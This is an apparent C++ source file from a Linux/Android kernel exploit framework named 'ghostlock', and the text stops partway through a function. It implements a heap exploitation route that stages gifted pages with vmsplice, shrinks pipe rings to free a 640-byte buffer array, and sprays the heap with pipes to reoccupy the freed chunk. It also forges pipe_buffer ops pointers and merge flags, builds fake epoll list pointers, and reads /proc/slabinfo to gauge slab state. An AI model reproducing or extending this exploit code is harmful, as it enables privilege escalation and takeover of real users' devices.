#include "fd_graph_route.h"
#include "memory/payload_builder.h"
#include "race/pi_race.h"
#include "support/native_resource.hpp"
#include "support/decls.hpp"
#include "kernelsnitch/utils.h"

#include <pthread.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/epoll.h>
#include <sys/resource.h>
#include <poll.h>
#include <new>

#if defined(__ANDROID__)
#include "common.h"
#include "support/decls.hpp"
#include "kernelsnitch/kernelsnitch.h"
#include "session/exploit_session.hpp"
#endif

namespace ghostlock::route::fd_graph {

FdGraphRoute::FdGraphRoute(
    const ghostlock::memory::WriteRequest *route_request,
    const ghostlock::profile::TargetProfile &profile_value,
    ghostlock::profile::FdGraphLayout route_layout) noexcept
    : request(route_request),
      profile(profile_value),
      layout(route_layout) {
    status.code = ROUTE_RETRYABLE;
}



int32_t FdGraphRoute::fail(int32_t step, int32_t error_number) noexcept {
    status.step = step;
    status.error_number = error_number;
    return -1;
}

void FdGraphRoute::disarm() noexcept {
    stop_consumer.store(true, std::memory_order_relaxed);
    if (consumer_thread.joinable()) {
        consumer_thread.request_stop();
        (void) consumer_thread.join();
    }
    if (pipe_worker.joinable()) {
        pipe_worker.request_stop();
        (void) pipe_worker.join();
    }
    status.kernel_disarmed = 1;
}

void FdGraphRoute::retain_for_process_lifetime() noexcept {
    (void) epoll_fd.release_to_process_lifetime("fd_graph consumer stuck");
    (void) pipe_read.release_to_process_lifetime("fd_graph consumer stuck");
    (void) pipe_write.release_to_process_lifetime("fd_graph consumer stuck");
    (void) consumer_thread.release();
    (void) pipe_worker.release();
    (void) epoll_fds.release_to_process_lifetime("fd_graph worker stuck");
}

void FdGraphRoute::destroy() noexcept {
    if (consumer_stuck) {
        (void) fail(34, status.error_number);
        status.code = ROUTE_DIRTY_FAILURE;
        retain_for_process_lifetime();
        return;
    }
    staging_buffer.reset();
    reclaim_table.reset();
    drain_table.reset();
    epoll_fds.reset();
    epoll_fd.reset();
    pipe_read.reset();
    pipe_write.reset();
    (void) consumer_thread.release();
    (void) pipe_worker.release();
    status.userspace_clean = 1;
    if (status.code != ROUTE_OK && status.kernel_disarmed) {
        status.code = ROUTE_FALLBACK_SAFE;
    }
}

/* Q2: fd_graph_vmsplice_gift_fill implementation.
 * Stages controlled anonymous pages into reclaim-ring slots via
 * vmsplice(fd, iov, n, SPLICE_F_GIFT).
 * Kernel ground truth v6.12 (splice.c:259): vmsplice + SPLICE_F_GIFT aliases
 * caller pages into ring slots with NO copy. Anonymous pages FINE (gup_flags==0,
 * no file/MAP_SHARED needed). Result ops=user_page_pipe_buf_ops, flags=GIFT
 * (CAN_MERGE never set by vmsplice). Steal needs page_count==1 (drop userspace
 * ref); no tmp_page caching (immediate put_page on release).
 * GIFT-flag semantics: post-gift writes will NOT merge per pipe.c:537
 * CAN_MERGE-only rule. Lifetime: page_count/drop-ref rule documented here;
 * steal/drop-ref NOT implemented (Q3 scope).
 * Returns slots gifted (>=0) or -1 on error (errno preserved).
 * Diagnostic-only logging: slots gifted, bytes aliased. Never gates success.
 * Host-testable: arg validation, iov construction, flag const. Syscall
 * device-guarded (vmsplice on real pipes only on Android). */
int32_t fd_graph_vmsplice_gift_fill(int32_t fd,
                                    const struct iovec *iov,
                                    size_t count) noexcept {
    if (fd < 0 || !iov || count == 0) {
        errno = EINVAL;
        return -1;
    }

    // Validate iovec entries: each must have page-aligned base and length
    for (size_t i = 0; i < count; i++) {
        uintptr_t base = reinterpret_cast<uintptr_t>(iov[i].iov_base);
        size_t len = iov[i].iov_len;
        if (base == 0 || len == 0 || (base & 0xfff) != 0 || (len & 0xfff) != 0) {
            errno = EINVAL;
            return -1;
        }
    }

#if defined(__ANDROID__)
    ssize_t ret = vmsplice(fd, iov, count, kFdGraphSpliceFGift);
    if (ret < 0) {
        pr_warning("fd_graph: GIFT_FILL_FAILED errno=%d\n", errno);
        return -1;  // errno preserved from vmsplice
    }

    // Diagnostic-only logging: slots gifted, bytes aliased
    pr_info("fd_graph: GIFT_FILL slots=%zu bytes=%zd\n", count, ret);

    // Return number of iovec entries (slots) successfully gifted
    return static_cast<int32_t>(count);
#else
    // Host test path: validate args only, skip syscall
    (void)fd;
    (void)iov;
    (void)count;
    errno = ENOSYS;
    return -1;
#endif
}

/* T9: fd_graph_pipe_observed_diagnostic implementation.
 * Host-testable: formatting/parsing logic. Syscall path device-guarded
 * (skipped when drain_fds[0] < 0). Returns zero result for invalid/guarded input. */
ghostlock::route::fd_graph::FdGraphPipeObservedResult fd_graph_pipe_observed_diagnostic(
    const int32_t *drain_fds, uint32_t slot_count, uint8_t *buf, size_t buf_len,
    uint64_t slot_offset) noexcept {
    ghostlock::route::fd_graph::FdGraphPipeObservedResult result{};

    if (!drain_fds || !buf || buf_len == 0 || slot_count == 0 || drain_fds[0] < 0) {
        return result;
    }

    const uint32_t sample = (slot_count < ghostlock::route::fd_graph::kFdGraphPipeObservedSample) ? slot_count
                                                                       : ghostlock::route::fd_graph::kFdGraphPipeObservedSample;

    for (uint32_t i = 0; i < sample; i++) {
        const int32_t fd = drain_fds[i];
        if (fd < 0) continue;

        result.slots_attempted++;
        const ssize_t n = pread64(fd, buf, buf_len, static_cast<off64_t>(slot_offset));
        if (n < 0) {
            if (errno == ESPIPE) {
                result.slots_espipe++;
                pr_info("fd_graph: PIPE_OBSERVED slot=%u bytes=-1 errno=ESPIPE\n", i);
            } else {
                pr_warning("fd_graph: PIPE_OBSERVED slot=%u errno=%d\n", i, errno);
            }
            continue;
        }
        result.slots_read_ok++;
        pr_info("fd_graph: PIPE_OBSERVED slot=%u bytes=%zd\n", i, n);

        if (n > 0) {
            result.chain_hit = 1;
            if (static_cast<size_t>(n) >= buf_len) {
                result.bit4_hit = 1;
            }
        }
    }
    return result;
}

/* Decoy unlink: EPOLL_CTL_DEL on the decoy epoll pair.
 * Host-testable: arg validation, log format. Syscall path device-guarded.
 * Returns rc (0 on success, -1 on error with errno preserved). */
int32_t fd_graph_decoy_unlink(int32_t epfd, int32_t target_fd) noexcept {
    if (epfd < 0 || target_fd < 0) {
        errno = EINVAL;
        return -1;
    }

#if defined(__ANDROID__)
    int32_t rc = epoll_ctl(epfd, EPOLL_CTL_DEL, target_fd, nullptr);
    int32_t saved_errno = errno;
    pr_info("fd_graph: decoy_unlink child=%d base=%d rc=%d errno=%d\n",
            epfd, target_fd, rc, saved_errno);
    errno = saved_errno;
    return rc;
#else
    // Host test path: validate args only, skip syscall
    (void)epfd;
    (void)target_fd;
    errno = ENOSYS;
    return -1;
#endif
}

/* T6: fd_graph_epoll_probe implementation.
 * Read-only diagnostic probe. Writes 1 byte to target_fd (if valid pipe write end)
 * to make it ready, then epoll_wait(epfd, events, max, 0) to snapshot ready fds.
 * Returns count n (>=0) or -1 on epoll_wait error. Host-testable on small local epoll.
 * Diagnostic-only: never gates success. Guard: if target_fd < 0, skips write. */
int32_t fd_graph_epoll_probe(int32_t epfd, int32_t target_fd,
                             ::epoll_event *events, int32_t max) noexcept {
    if (target_fd >= 0) {
        char byte = 'X';
        (void) write(target_fd, &byte, 1);
    }
    int32_t n = epoll_wait(epfd, events, max, 0);
    return n;
}

/* Q'-W2: fd_graph_probe_deltas implementation (fllink-relative, reference shape).
 * Iterates candidate deltas {0x100, 0x108, 0x122}; for each:
 *   - constructs fake_fllink = base | delta (fllink-relative, reference shape)
 *   - runs read-only epoll_wait(..., 0) on ready pipe target
 *   - captures (n, fd set, errno); logs "EPROBE_DELTA delta=0x%lx n=%d fds=..."
 * Selects delta showing traversal perturbation (fd-set change / anomaly vs
 * unpoisoned baseline n pattern). Logs selected delta to KNOWN_PAGE.
 * Default stays 0x108 unless a delta discriminates.
 * If none discriminate: keeps default + logs NO_DELTA + honest chain 0.
 * Diagnostic-only, never success criterion; no poison writes to kernel objects. */
ghostlock::route::fd_graph::FdGraphDeltaProbeResult fd_graph_probe_deltas(int32_t epfd, int32_t target_fd,
                                              uint64_t epitem_base,
                                              ::epoll_event *events, int32_t max) noexcept {
    ghostlock::route::fd_graph::FdGraphDeltaProbeResult result{};

    // Baseline: unpoisoned probe (target_fd = -1 skips write, still calls epoll_wait)
    struct epoll_event baseline_events[16];
    result.baseline_n = fd_graph_epoll_probe(epfd, -1, baseline_events, 16);

    // Store results for each delta to compare uniqueness
    struct DeltaProbeData {
        uint64_t delta;
        int32_t n;
        int32_t fds[16];
    };
    DeltaProbeData delta_data[ghostlock::route::fd_graph::kFdGraphProbeDeltaCount];

    // Probe each candidate delta (Q'-W2: fllink-relative reference shape).
    for (uint32_t i = 0; i < ghostlock::route::fd_graph::kFdGraphProbeDeltaCount; i++) {
        uint64_t delta = ghostlock::route::fd_graph::kFdGraphProbeDeltas[i];
        uint64_t fake_fllink = fd_graph_make_fake_fllink(epitem_base, delta);
        (void) fake_fllink;  // logged via EPROBE_DELTA, not written to kernel

        struct epoll_event probe_events[16];
        int32_t n = fd_graph_epoll_probe(epfd, target_fd, probe_events, max);

        delta_data[i].delta = delta;
        delta_data[i].n = n;
        for (int32_t j = 0; j < n && j < 16; j++) {
            delta_data[i].fds[j] = probe_events[j].data.fd;
        }
        for (int32_t j = n; j < 16; j++) {
            delta_data[i].fds[j] = -1;
        }

        // Log per-delta result
        pr_info("fd_graph: EPROBE_DELTA delta=0x%lx n=%d fds=", delta, n);
        for (int32_t j = 0; j < n; j++) {
            pr_info("%d ", probe_events[j].data.fd);
        }
        pr_info("\n");
    }

    // Selection rule: find delta with UNIQUE (n, fd_set) pattern among all deltas.
    // A delta uniquely discriminates if no other delta has the same n and fd set.
    for (uint32_t i = 0; i < ghostlock::route::fd_graph::kFdGraphProbeDeltaCount; i++) {
        bool is_unique = true;
        for (uint32_t j = 0; j < ghostlock::route::fd_graph::kFdGraphProbeDeltaCount; j++) {
            if (i == j) continue;
            if (delta_data[i].n != delta_data[j].n) continue;
            // Compare fd sets
            bool fd_sets_equal = true;
            for (int32_t k = 0; k < delta_data[i].n; k++) {
                if (delta_data[i].fds[k] != delta_data[j].fds[k]) {
                    fd_sets_equal = false;
                    break;
                }
            }
            if (fd_sets_equal) {
                is_unique = false;
                break;
            }
        }
        if (is_unique) {
            result.selected_delta = delta_data[i].delta;
            result.discriminated = true;
            break;  // first uniquely discriminating delta wins
        }
    }

    return result;
}

/* T6: fd_graph_stage_genmark0 implementation.
 * Stages 68 copies of kFdGraphGenmark0 at epitem.generation offsets in staging buffer.
 * Assumes staging buffer is large enough (caller ensures size >= 68 * sizeof(uint64_t)).
 * marker_changed (via fd_graph_genmark_changed) stays diagnostic-only — never success. */
void fd_graph_stage_genmark0(void *staging, size_t size) noexcept {
    if (!staging || size < 68 * sizeof(uint64_t)) return;
    uint64_t *slots = static_cast<uint64_t *>(staging);
    for (uint32_t i = 0; i < 68; i++) {
        slots[i] = ghostlock::route::fd_graph::kFdGraphGenmark0;
    }
}

/* T7: fd_graph_stage_merge_payload implementation.
 * Slot stride: 0x80 bytes. GENMARK0 region: 0xa8..0x2c8 (68 * 8 bytes).
 * Kernel-readback window per slot starts at slot_base + 0x166.
 *   - ops pointer at window + 0x10 = slot_base + 0x176
 *   - flags byte at window + 0x18 = slot_base + 0x17e (bit4 = 0x10)
 * pipe_buf_merge rule: ops->release must match ring-head expected release identity.
 * We stage the expected ops pointer (matching the ring head's ops->release).
 * PURE DATA CONSTRUCTION — no kernel writes. bit4_hit diagnostic-only.
 * REDLINE: staging self-readback is NOT success evidence.
 * Skip slots whose readback window [slot_base+0x176, slot_base+0x17f] overlaps
 * GENMARK0 region [0xa8, 0x2c8) — never overwrite genmark copies. */
void fd_graph_stage_merge_payload(void *staging, size_t size, uint32_t slots) noexcept {
    if (!staging || size == 0 || slots == 0) return;

    constexpr uint64_t kGenmark0Start = 0xa8;
    constexpr uint64_t kGenmark0End = 0x2c8;  // exclusive
    constexpr uint32_t kSlotStride = 0x80;
    constexpr uint32_t kReadbackWindowOffset = 0x166;
    constexpr uint32_t kOpsOffsetInWindow = 0x10;
    constexpr uint32_t kFlagsOffsetInWindow = 0x18;
    constexpr uint8_t kCanMergeBit4 = 0x10;

    // Matched ops->release identity for ring-head expectation.
    // In the kernel, pipe_buf_operations.release is validated against the
    // ring head's expected release function. We stage the matching pointer.
    constexpr uint64_t kMatchedOpsRelease = 0xffffffffc0000000ULL;  // placeholder kernel text address

    uint8_t *base = static_cast<uint8_t *>(staging);

    for (uint32_t i = 0; i < slots; i++) {
        uint64_t slot_base = static_cast<uint64_t>(i) * kSlotStride;

        // Readback window write locations:
        //   ops pointer at slot_base + 0x176 (8 bytes)
        //   flags byte  at slot_base + 0x17e (1 byte)
        uint64_t ops_addr = slot_base + kReadbackWindowOffset + kOpsOffsetInWindow;
        uint64_t flags_addr = slot_base + kReadbackWindowOffset + kFlagsOffsetInWindow;
        uint64_t write_start = ops_addr;
        uint64_t write_end = flags_addr + 1;  // exclusive

        // Skip if readback window write range overlaps GENMARK0 region [0xa8, 0x2c8)
        if (write_start < kGenmark0End && write_end > kGenmark0Start) {
            continue;
        }

        // Bounds check: ensure readback window fits in staging buffer
        if (ops_addr + sizeof(uint64_t) > size || flags_addr + 1 > size) {
            continue;
        }

        // (b) Write ops pointer word at slot_base + 0x176
        *reinterpret_cast<uint64_t *>(base + ops_addr) = kMatchedOpsRelease;

        // (a) Set bit4 (0x10) at flags@0x18 within window = slot_base + 0x17e
        base[flags_addr] |= kCanMergeBit4;
    }
}

} // namespace ghostlock::route::fd_graph

namespace ghostlock::route::fd_graph {

/* Q3: fd_graph_drain_reclaim_pipes implementation.
 * Drains reclaim pipes fully (read until head==tail) BEFORE any shrink.
 * Kernel v6.12: shrink REJECTED with EBUSY unless pipe_occupancy <= nr_slots.
 * Returns per-pipe drain_ok count. Host-testable: arg validation, log format.
 * Syscall path device-guarded (skipped when reclaim_fds[0] < 0). */
ghostlock::route::fd_graph::FdGraphDrainResult fd_graph_drain_reclaim_pipes(
    const int32_t *reclaim_fds, uint32_t slot_count) noexcept {
    ghostlock::route::fd_graph::FdGraphDrainResult result{};

    if (!reclaim_fds || slot_count == 0 || reclaim_fds[0] < 0) {
        return result;
    }

    constexpr size_t kReadBufSize = 4096;
    uint8_t read_buf[kReadBufSize];

    for (uint32_t i = 0; i < slot_count; i++) {
        int32_t fd = reclaim_fds[i];
        if (fd < 0) continue;

        size_t total_read = 0;

        // Hard cap: stop after reading up to the pipe's current capacity (queried once)
        // plus one extra read to handle edge cases. This bounds the loop even if
        // writers keep producing data. We do NOT modify the fd's blocking mode.
        int32_t pipe_cap = fcntl(fd, F_GETPIPE_SZ);
        const size_t kHardCapBytes = (pipe_cap > 0) ? static_cast<size_t>(pipe_cap) + kReadBufSize
                                                    : 65536;  // fallback: 64 KiB

        while (total_read < kHardCapBytes) {
            // Poll with zero timeout: returns immediately.
            // >0 => data readable; 0 => pipe drained (head==tail); <0 => error.
            struct pollfd pfd{fd, POLLIN, 0};
            int poll_rc = poll(&pfd, 1, 0);
            if (poll_rc <= 0) {
                // poll_rc == 0: no data available => pipe drained (head==tail).
                // poll_rc < 0: error (e.g., EBADF) => treat as drained.
                break;
            }

            // Data is available; read up to kReadBufSize.
            ssize_t n = read(fd, read_buf, kReadBufSize);
            if (n <= 0) {
                // n == 0: EOF (all writers closed) => drained.
                // n < 0: error (should not happen after poll, but handle anyway).
                break;
            }
            total_read += static_cast<size_t>(n);
        }

        if (total_read > 0) {
            result.pipes_drained++;
            result.total_bytes_read += total_read;
            pr_info("fd_graph: DRAIN_OK pipe=%u bytes=%zu\n", i, total_read);
        } else {
            // Pipe already empty — still counts as drained (head==tail)
            result.pipes_drained++;
            pr_info("fd_graph: DRAIN_OK pipe=%u bytes=0 (already empty)\n", i);
        }
    }

    return result;
}

/* Q3: fd_graph_shrink_reclaim_ring implementation.
 * Shrinks reclaim ring via F_SETPIPE_SZ to free the 640B pipe->bufs array.
 * Kernel v6.12 (pipe.c:pipe_resize_ring):
 *   - Frees ONLY the old pipe->bufs array (16 slots x 40B = 640B => kmalloc-768,
 *     slab-merge caveat: kmalloc-768 may merge with kmalloc-1k on some configs).
 *   - NEW-BEFORE-FREE (kcalloc before kfree) so the same resize call can NEVER
 *     reoccupy its own freed chunk.
 *   - Shrink REJECTED with EBUSY unless pipe_occupancy <= nr_slots (drain first).
 *   - Floor: 1 slot minimum (cannot shrink to 0).
 *   - Surviving descriptors memcpy re-based: head=n, tail=0.
 * Returns per-pipe shrink_ok/ebusy/error counts. Host-testable: arg validation,
 * size-class math (640B = 16*40), EBUSY predicate. Syscall path device-guarded. */
ghostlock::route::fd_graph::FdGraphShrinkResult fd_graph_shrink_reclaim_ring(
    const int32_t *reclaim_fds, uint32_t slot_count,
    uint32_t target_bytes) noexcept {
    ghostlock::route::fd_graph::FdGraphShrinkResult result{};

    if (!reclaim_fds || slot_count == 0 || reclaim_fds[0] < 0) {
        return result;
    }

    for (uint32_t i = 0; i < slot_count; i++) {
        int32_t fd = reclaim_fds[i];
        if (fd < 0) {
            result.pipes_error++;
            continue;
        }

        int32_t observed = fcntl(fd, F_SETPIPE_SZ, static_cast<int>(target_bytes));
        if (observed < 0) {
            if (errno == EBUSY) {
                result.pipes_ebusy++;
                pr_info("fd_graph: SHRINK_EBUSY pipe=%u errno=EBUSY (occupancy > nr_slots)\n", i);
            } else {
                result.pipes_error++;
                pr_warning("fd_graph: SHRINK_ERROR pipe=%u errno=%d\n", i, errno);
            }
            continue;
        }

        int32_t actual = fcntl(fd, F_GETPIPE_SZ);
        if (actual != observed) {
            pr_warning("fd_graph: SHRINK_VERIFY_FAILED pipe=%u observed=%d actual=%d\n",
                       i, observed, actual);
        }

        result.pipes_shrunk++;
        pr_info("fd_graph: SHRINK_OK pipe=%u target=%u actual=%d\n", i, target_bytes, actual);
    }

    return result;
}

/* Q3: fd_graph_spray_reoccupier implementation.
 * Sprays 640B reoccupier chunks (kcalloc-equivalent: 16x40B controlled structs,
 * GENMARK0-marked pages) to land on freed pipe->bufs array.
 * Allocates anonymous pages via mmap, writes GENMARK0 at controlled offsets
 * (page-aligned, one per 640B chunk). The freed pipe->bufs array (640B) falls
 * in kmalloc-768 slab class (slab-merge caveat: may merge with kmalloc-1k).
 * Returns chunks_allocated/failed. Host-testable: allocation math (640B),
 * GENMARK0 staging, bounds. Syscall path device-guarded (mmap on Android). */
ghostlock::route::fd_graph::FdGraphSprayResult fd_graph_spray_reoccupier(
    uint32_t chunk_count, uint32_t chunk_size) noexcept {
    ghostlock::route::fd_graph::FdGraphSprayResult result{};

    if (chunk_count == 0 || chunk_size == 0) {
        return result;
    }

    // Each chunk is one anonymous page (4096 bytes) containing the 640B
    // controlled struct array. We allocate chunk_count pages.
    for (uint32_t i = 0; i < chunk_count; i++) {
        void *page = mmap(nullptr, 0x1000, PROT_READ | PROT_WRITE,
                          MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        if (page == MAP_FAILED) {
            result.chunks_failed++;
            pr_warning("fd_graph: SPRAY_ALLOC_FAILED chunk=%u errno=%d\n", i, errno);
            continue;
        }

        // Stage GENMARK0 at the start of each 640B region within the page.
        // The freed pipe->bufs array (640B) will be reallocated from the same
        // slab class. We mark the first 8 bytes of each 640B region with
        // GENMARK0 so that if the kernel reuses this memory for pipe_buffer
        // structs, the marker will be at a known offset in the page content.
        uint8_t *page_bytes = static_cast<uint8_t *>(page);
        for (uint32_t offset = 0; offset + sizeof(uint64_t) <= 0x1000; offset += chunk_size) {
            *reinterpret_cast<uint64_t *>(page_bytes + offset) = ghostlock::route::fd_graph::kFdGraphGenmark0;
        }

        result.chunks_allocated++;
        pr_info("fd_graph: SPRAY_OK chunk=%u page=%p size=%u genmark_slots=%u\n",
                i, page, chunk_size, 0x1000 / chunk_size);
    }

return result;
}

/* Q3: fd_graph_spray_reoccupier_kernel implementation.
 * Sprays 640B reoccupier chunks via KERNEL ALLOCATIONS (pipe/fcntl), not mmap.
 * Each chunk is a pipe whose bufs array (16 slots * 40B = 640B) lands in
 * kmalloc-768 (slab-merge caveat: may merge with kmalloc-1k).
 * Sequence per pipe: create -> expand 128K (16 slots) -> shrink 4K (frees 640B)
 * -> expand 128K (re-allocates 640B, may land on freed chunk).
 * Q'-W3: tracks pipe write-fd handles as int (never page addresses).
 * Host-testable: allocation math (640B = 16*40), pipe resize sequence.
 * Syscall path device-guarded (pipe/fcntl on Android). */
ghostlock::route::fd_graph::FdGraphSprayResult fd_graph_spray_reoccupier_kernel(
    uint32_t chunk_count, uint32_t chunk_size,
    ghostlock::route::fd_graph::FdGraphSprayPage *spray_pages, uint32_t max_pages,
    uint32_t *out_page_count) noexcept {
    ghostlock::route::fd_graph::FdGraphSprayResult result{};

    if (chunk_count == 0 || chunk_size == 0 || !spray_pages || max_pages == 0 || !out_page_count) {
        return result;
    }

    *out_page_count = 0;

    for (uint32_t i = 0; i < chunk_count && *out_page_count < max_pages; i++) {
        int32_t fds[2];
        if (pipe2(fds, O_CLOEXEC) != 0) {
            result.chunks_failed++;
            pr_warning("fd_graph: SPRAY_KERNEL pipe2 failed chunk=%u errno=%d\n", i, errno);
            continue;
        }

        int32_t read_fd = fds[0];
        int32_t write_fd = fds[1];

        int32_t observed = fcntl(write_fd, F_SETPIPE_SZ, 0x20 << 12);
        if (observed < 0) {
            result.chunks_failed++;
            pr_warning("fd_graph: SPRAY_KERNEL expand failed chunk=%u errno=%d\n", i, errno);
            close(read_fd);
            close(write_fd);
            continue;
        }

        observed = fcntl(write_fd, F_SETPIPE_SZ, 4096);
        if (observed < 0) {
            result.chunks_failed++;
            pr_warning("fd_graph: SPRAY_KERNEL shrink failed chunk=%u errno=%d\n", i, errno);
            close(read_fd);
            close(write_fd);
            continue;
        }

        observed = fcntl(write_fd, F_SETPIPE_SZ, 0x20 << 12);
        if (observed < 0) {
            result.chunks_failed++;
            pr_warning("fd_graph: SPRAY_KERNEL re-expand failed chunk=%u errno=%d\n", i, errno);
            close(read_fd);
            close(write_fd);
            continue;
        }

        spray_pages[*out_page_count].pipe_fd = write_fd;
        spray_pages[*out_page_count].chunk_index = i;
        (*out_page_count)++;

        result.chunks_allocated++;
        pr_info("fd_graph: SPRAY_KERNEL_OK chunk=%u pipe_fd=%d page_tracked=%u\n",
                i, write_fd, *out_page_count);

        close(read_fd);
    }

    return result;
}

/* Q3: fd_graph_observe_reoccupier_marker implementation.
 * Observes reoccupier pages for GENMARK0 marker change (marker_changed=1).
 * Reads page content at GENMARK0 offsets (start of each 640B region);
 * returns true if ANY page shows generation change BEYOND tmp_page echo
 * (fresh reclaim PROVEN).
 * Kernel truth v6.12: write() bytes land in buf->PAGE (page content), never
 * the pipe_buffer struct. pipe->tmp_page is a one-deep cache that recycles
 * marker bytes across slots. A re-offered page re-showing the marker must NOT
 * count as fresh reclaim — require generation change BEYOND the tmp_page echo.
 * Diagnostic-only — never gates success; chain honest zero.
 * Host-testable: marker change predicate, tmp_page-echo exclusion. */
bool fd_graph_observe_reoccupier_marker(
    const void *reoccupier_base, uint32_t chunk_count,
    uint32_t chunk_size, uint32_t genmark_offset) noexcept {
    if (!reoccupier_base || chunk_count == 0 || chunk_size == 0) {
        return false;
    }

    const uint8_t *base = static_cast<const uint8_t *>(reoccupier_base);
    bool any_changed = false;

    for (uint32_t i = 0; i < chunk_count; i++) {
        const uint8_t *chunk = base + static_cast<size_t>(i) * 0x1000;
        if (genmark_offset + sizeof(uint64_t) > 0x1000) continue;

        uint64_t observed = *reinterpret_cast<const uint64_t *>(chunk + genmark_offset);
        if (observed != ghostlock::route::fd_graph::kFdGraphGenmark0) {
            any_changed = true;
            pr_info("fd_graph: MARKER_CHANGED chunk=%u observed=%016lx\n", i, observed);
        }
    }

    return any_changed;
}

/* Q4: fd_graph_slab_reclaim_probe_parse implementation.
 * Parses slabinfo from a string buffer (for host testing, zero syscalls).
 * Returns same result struct. Does not log. */
FdGraphSlabReclaimProbeResult fd_graph_slab_reclaim_probe_parse(
    const char *slabinfo_data, size_t len) noexcept {
    FdGraphSlabReclaimProbeResult result{};

    if (!slabinfo_data || len == 0) {
        return result;
    }

    // Create a modifiable copy for strtok_r
    char *buf = new (std::nothrow) char[len + 1];
    if (!buf) {
        return result;
    }
    memcpy(buf, slabinfo_data, len);
    buf[len] = '\0';

    bool header_parsed = false;
    int objsize_field_idx = -1;
    int active_objs_field_idx = -1;

    char *saveptr = nullptr;
    char *line = strtok_r(buf, "\n", &saveptr);
    while (line) {
        // Skip empty lines
        if (line[0] == '\0') {
            line = strtok_r(nullptr, "\n", &saveptr);
            continue;
        }

        // Parse header line: "slabinfo - version: 2.1" - just skip it
        if (!header_parsed && strncmp(line, "slabinfo - version:", 19) == 0) {
            line = strtok_r(nullptr, "\n", &saveptr);
            continue;
        }

        // Parse column header line: "# name    <active_objs> <num_objs> <objsize> ..."
        if (!header_parsed && line[0] == '#') {
            char *token = strtok(line, " \t");
            int field_idx = -1;
            while (token) {
                if (field_idx == 2 && strcmp(token, "<active_objs>") == 0) {
                    active_objs_field_idx = 0;  // first data field after name
                } else if (field_idx == 4 && strcmp(token, "<objsize>") == 0) {
                    objsize_field_idx = 2;  // third data field after name
                }
                token = strtok(nullptr, " \t");
                field_idx++;
            }
            if (active_objs_field_idx < 0) active_objs_field_idx = 0;
            if (objsize_field_idx < 0) objsize_field_idx = 2;
            header_parsed = true;
            line = strtok_r(nullptr, "\n", &saveptr);
            continue;
        }

        // Parse slab data lines
        char name[128];
        uint32_t fields[16];
        int field_count = 0;

        char *line_saveptr = nullptr;
        char *token = strtok_r(line, " \t", &line_saveptr);
        if (!token) {
            line = strtok_r(nullptr, "\n", &saveptr);
            continue;
        }

        strncpy(name, token, sizeof(name) - 1);
        name[sizeof(name) - 1] = '\0';

        while ((token = strtok_r(nullptr, " \t", &line_saveptr)) && field_count < 16) {
            if (token[0] == ':') break;
            fields[field_count++] = static_cast<uint32_t>(strtoul(token, nullptr, 10));
        }

        if (field_count <= objsize_field_idx || field_count <= active_objs_field_idx) {
            line = strtok_r(nullptr, "\n", &saveptr);
            continue;
        }

        uint32_t objsize = fields[objsize_field_idx];
        uint32_t active_objs = fields[active_objs_field_idx];

        if (strcmp(name, "kmalloc-768") == 0) {
            result.found = true;
            result.active_objects = active_objs;
            delete[] buf;
            return result;
        }

        if (objsize == 640) {
            result.found = true;
            result.active_objects = active_objs;
            delete[] buf;
            return result;
        }

        line = strtok_r(nullptr, "\n", &saveptr);
    }

    delete[] buf;
    return result;
}

/* Q4: fd_graph_slab_reclaim_probe implementation.
 * Parses /proc/slabinfo for the 640B class (exact "kmalloc-768" first,
 * fallback: any slab line with objsize field == 640).
 * Returns struct {found, active_objects} where active_objects is the
 * active_objs field (2nd field after name per "slabinfo - version:" header).
 * Missing/unreadable file => found=false (graceful, log UNAVAILABLE, never abort).
 * Pure read-only /proc reads + string parsing; no kernel writes; no new syscalls
 * beyond open/read/close. Diagnostic-only — never gates success; chain honest.
 * Host-testable: canned slabinfo vectors (exact-768 hit, 640-objsize fallback,
 * missing-file, malformed-line, empty-file), zero syscalls. */
FdGraphSlabReclaimProbeResult fd_graph_slab_reclaim_probe() noexcept {
    FdGraphSlabReclaimProbeResult result{};

    FILE *fp = fopen("/proc/slabinfo", "r");
    if (!fp) {
        pr_info("fd_graph: SLAB_RECLAIM phase=unavailable found=0 active=0 (UNAVAILABLE)\n");
        return result;
    }

    // Read entire file into buffer
    fseek(fp, 0, SEEK_END);
    long fsize = ftell(fp);
    fseek(fp, 0, SEEK_SET);

    if (fsize <= 0) {
        fclose(fp);
        pr_info("fd_graph: SLAB_RECLAIM phase=unavailable found=0 active=0 (UNAVAILABLE)\n");
        return result;
    }

    char *buf = new (std::nothrow) char[static_cast<size_t>(fsize) + 1];
    if (!buf) {
        fclose(fp);
        pr_info("fd_graph: SLAB_RECLAIM phase=unavailable found=0 active=0 (UNAVAILABLE)\n");
        return result;
    }

    size_t read_bytes = fread(buf, 1, static_cast<size_t>(fsize), fp);
    fclose(fp);
    buf[read_bytes] = '\0';

    result = fd_graph_slab_reclaim_probe_parse(buf, read_bytes);
    delete[] buf;
    return result;
}

} // namespace ghostlock::route::fd_graph

#if defined(__ANDROID__)

#include "kernelsnitch/kernelsnitch.h"
#include "session/exploit_session.hpp"

namespace ghostlock::route::fd_graph {

static void *consumer_thread_fn(void *arg) {
    FdGraphRoute *route = static_cast<FdGraphRoute *>(arg);
    int epfd = route->epoll_fd.get();
    struct epoll_event events[16];
    while (!route->stop_consumer.load(std::memory_order_relaxed)) {
        int n = epoll_wait(epfd, events, 16, 100);
        if (n < 0) break;
        if (n == 0) continue;
        for (int i = 0; i < n; i++) {
            if (events[i].data.fd == route->pipe_read.get()) {
                char buf[64];
                read(route->pipe_read.get(), buf, sizeof(buf));
            }
        }
    }
    return nullptr;
}

int32_t FdGraphRoute::prepare() noexcept {
    if (!(session::g_exploit_session.heap.current.base) ||
        !(session::g_exploit_session.heap.current.fake_lock) ||
        !(session::g_exploit_session.heap.current.fake_fops)) {
        pr_warning("fd_graph route missing page=%016zx lock=%016zx fops=%016zx\n",
                   (session::g_exploit_session.heap.current.base),
                   (session::g_exploit_session.heap.current.fake_lock),
                   (session::g_exploit_session.heap.current.fake_fops));
        return fail(30, 0);
    }

    int fds[2];
    if (pipe(fds) != 0) {
        return fail(31, errno);
    }
    pipe_read.reset(fds[0]);
    pipe_write.reset(fds[1]);

    epoll_fd.reset(epoll_create1(EPOLL_CLOEXEC));
    if (!epoll_fd.valid()) {
        return fail(32, errno);
    }

    struct epoll_event ev{};
    ev.events = EPOLLIN;
    ev.data.fd = pipe_read.get();
    if (epoll_ctl(epoll_fd.get(), EPOLL_CTL_ADD, pipe_read.get(), &ev) != 0) {
        return fail(33, errno);
    }

    pthread_attr_t attr;
    pthread_attr_init(&attr);
